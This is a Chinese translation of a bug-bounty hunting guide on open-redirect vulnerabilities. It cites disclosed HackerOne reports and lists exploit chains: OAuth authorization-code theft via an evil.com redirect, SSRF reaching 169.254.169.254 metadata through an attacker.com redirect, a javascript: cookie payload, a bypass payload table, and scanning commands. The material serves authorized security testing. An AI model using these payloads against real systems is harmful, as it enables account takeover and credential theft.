> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-open-redirect.md](../../disclosed-reports/hunt-open-redirect.md)

# 已公开披露报告：开放重定向

模式库基于公开漏洞赏金报告构建。**以下引用的 7 篇**均可点击且内容经核实；其余模式来自公开披露的操作者知识。本技能的 `report_count` 此前在没有支撑语料库的情况下断言，现按本目录 README 的约定，核对为实际引用的数量（7）。

---

## 引用公开示例

### 路径形重定向（`/<full-url>`）

- **来源：** 一个库存主机接受完整 URL 作为路径片段并重定向到该地址（<https://hackerone.com/reports/469803>，$1,200）。
- **模式形态：** 路由器将第一个路径片段视为目的地。任何路径以 URL 或 `//host` 开头的请求都会离开源。
- **关键技巧：** 尝试 `https://target/<https://evil>`、`//evil.example`、`/%2F%2Fevil.example`、`https:evil.example` 以及反斜杠变体；解析器差异就是漏洞。
- **为何重要：** 容易发现且易于证明；串联时（OAuth、SSO 或受信任域白名单）才有回报。

### 登出/登录时由参数驱动的重定向

- **来源：** 一个旅游网站的登出链接携带 `rurl` 参数，未经验证即用作登出后的目的地（<https://hackerone.com/reports/1788006>）。
- **模式形态：** 重定向参数位于*认证*流程上，此时用户被引导去信任该 URL。登录、登出和邮箱确认路由上的 `?rurl=`、`?next=`、`?return=`、`?redirect=`、`?continue=`、`?dest=`。
- **关键技巧：** 从真实流程中收集参数名，然后将值换成外部主机。留意仅验证*前缀*的白名单检查（`https://target.example.evil.example`）。
- **为何重要：** 登出后/登录后重定向是信任度最高的位置，也是最常见的钓鱼链。

### OAuth `state` 被用作重定向位置 → 账户接管

- **来源：** 一个 OAuth2 流程将重定向位置放入 `state` 参数而非 CSRF 令牌；修改它即可将授权响应重定向到攻击者控制的目的地，从而实现完整账户接管（<https://hackerone.com/reports/206591>）。
- **模式形态：** `state` 本应是绑定到会话的不可猜测 CSRF 值。当应用将其视为目的地时，攻击者就能选择授权码/令牌落到何处。
- **关键技巧：** 解码 `state`（base64/JSON/URL）并查找其中的 URL。然后将其设为你的监听器，观察授权码是否到达。可与 `hunt-oauth` 配合。
- **为何重要：** 重定向 → 令牌窃取 → ATO 才是赏金级别；这就是为什么当另一侧是身份流程时，“开放重定向”从不只是信息级。

### 通过客户端功能重定向（QR 扫描器、浏览器界面）

- **来源：** 一个浏览器的二维码扫描器打开所扫描的 URL 时未验证目的地，因此精心构造的二维码可将用户重定向到攻击者站点（<https://hackerone.com/reports/1946534>）。
- **模式形态：** 重定向不在服务器的 URL 处理中，而在将 URL 交给导航层的客户端功能中：QR 扫描器、“在应用中打开”横幅、分享面板、推送通知。
- **关键技巧：** 枚举每个将数据转为导航的客户端面，然后向其输入 `javascript:`、`intent:`、`file:` 和普通外部 URL。
- **为何重要：** 同类问题，不同传输通道，且通常不在 Web 应用的安全评审范围内。

### 移动端深度链接 / intent 重定向 → 会话数据窃取

- **来源：** 一个支付应用的深度链接功能和另一个应用的 URL Activity 都接受外部 URL 并直接导航，而未验证端点；携带敏感数据的头可能被暴露（<https://hackerone.com/reports/424443>，<https://hackerone.com/reports/401940>）。
- **模式形态：** 应用注册 scheme/host 并将传入的 URI 转发到 webview 或浏览器 intent。即使有校验，也只是检查 scheme 而非目的地，因此任何主机（或解析器差异主机）都可在附带应用头和 cookie 的情况下被访问。
- **关键技巧：** 从浏览器链接和 adb intent 向应用发送指向你自己主机的 URL；检查 webview 附加了哪些头/认证。然后针对白名单尝试 `@`、反斜杠和编码主机技巧。
- **为何重要：** 深度链接是在特权客户端内运行的重定向：影响的是会话材料，而不只是一次钓鱼跳转。

### 普通参数重定向 → 钓鱼

- **来源：** 一个内容站点的选择 URL 接受目的地参数并重定向到任意位置（<https://hackerone.com/reports/2957962>）。
- **模式形态：** 经典形式：`?url=`、`?link=`、`?to=` 被直接用于 `Location` 头或 `window.location`。单独严重性低，大多数项目仍会支付少量赏金或接受其作为利用链的一步。
- **关键技巧：** 用原始响应中的 `Location:` 头确认，而不仅仅是渲染后的 JS。然后检查目标域是否在任何白名单（支付、SSO、邮件链接）上，从而提升影响。
- **为何重要：** 将其作为利用链的一步报告，否则不报；单独通常为信息级至低危。

## 模式 1：开放重定向 → OAuth 授权码窃取 → ATO（严重，$12,500）

**利用链：**

1. 发现：`GET /redirect?url=https://evil.com` → 重定向到 evil.com
2. OAuth 配置：`redirect_uri` 必须位于 `target.com`（通配：`https://target.com/*`）
3. 构造 OAuth URL：

```
https://target.com/oauth/authorize?
  response_type=code&
  client_id=CLIENT_ID&
  redirect_uri=https://target.com/redirect%3Furl%3Dhttps%3A%2F%2Fevil.com
```

4. 受害者点击 → 重定向中带授权码 → `https://evil.com/?code=AUTH_CODE`
5. 攻击者用授权码换取访问令牌

**影响：** 完整账户接管，受害者除点击链接外无需任何交互。

---

## 模式 2：通过反斜杠实施开放重定向（低危，$500）

**端点：** `GET /login?next=/dashboard`
**绕过：** `GET /login?next=\\evil.com`

**原因：** `next` 值被传入 `window.location`；Windows 上的浏览器会将 `\\evil.com` 解释为 `//evil.com`。

**修复：** 验证 `next` 是以 `/` 开头且不含 `//` 的相对路径。

---

## 模式 3：通过 @ 混淆实施开放重定向（低危，$300）

**URL：** `https://target.com/redirect?url=https://target.com@evil.com`

**浏览器解析：** 用户名=`target.com`，主机=`evil.com` → 重定向到 evil.com。

---

## 模式 4：登出 + 开放重定向 → 钓鱼（中危，$1,500）

**端点：** `GET /logout?returnTo=https://evil.com`

**效果：** 用户被登出，随后重定向到 evil.com，该站点显示伪造的“会话已过期”登录表单。

**影响：** 受害者在看起来像 target.com 的攻击者控制页面上重新输入凭据。

---

## 模式 5：JavaScript URI 绕过（中危，$1,000）

**端点：** `GET /redirect?url=javascript:alert(document.cookie)`

**原因：** 应用只阻止 `http://` 和 `https://` 方案，遗漏了 `javascript:` URI。

**影响：** 视上下文而定，可导致 XSS 执行。

---

## 模式 6：服务端重定向 → SSRF（高危，$5,000）

**端点：** `GET /fetch?url=`（应用在服务端获取该 URL）

**如果应用在服务端跟随重定向：**

```
/fetch?url=https://attacker.com/redirect-to-metadata
```

**其中 attacker.com/redirect-to-metadata 返回：**

```http
HTTP/1.1 302 Found
Location: http://169.254.169.254/latest/meta-data/
```

**影响：** 通过开放重定向链实现 SSRF。

---

## 模式 7：API 响应中的开放重定向（中危，$800）

**端点：** `POST /api/oauth/callback` 返回带有重定向 URL 的 JSON。

**易受攻击的响应：**

```json
{"redirect_url": "https://target.com/dashboard?ref=USER_CONTROLLED_VALUE"}
```

**如果 `ref` 参数未清理即被反射进 redirect_url 构造中：**

```
ref=https://evil.com
```

---

## 绕过表

| 技术     | Payload                        | 说明               |
| -------- | ------------------------------ | ------------------ |
| 基础     | `https://evil.com`             | 最基础             |
| 协议相对 | `//evil.com`                   | 无 scheme          |
| 反斜杠   | `/\evil.com`                   | Windows 浏览器兼容 |
| @ 符号   | `https://target.com@evil.com`  | RFC 认证混淆       |
| 编码斜杠 | `%2Fevil.com`                  | URL 编码           |
| 空字节   | `evil.com%00target.com`        | 旧式 PHP/CGI       |
| 空白字符 | `evil.com%09`                  | 制表符             |
| 片段     | `https://evil.com#.target.com` | 片段锚点           |

---

## 工具参考

```bash
# openredirex
pip3 install openredirex
openredirex -l recon/target/redirect-candidates.txt -p https://evil.com

# gf + qsreplace + httpx
cat recon/target/urls.txt | gf redirect | \
  qsreplace "https://evil.com" | \
  httpx -follow-redirects -match-string "evil.com"

# nuclei
nuclei -u https://target.com -t redirect/ -severity medium,high
```
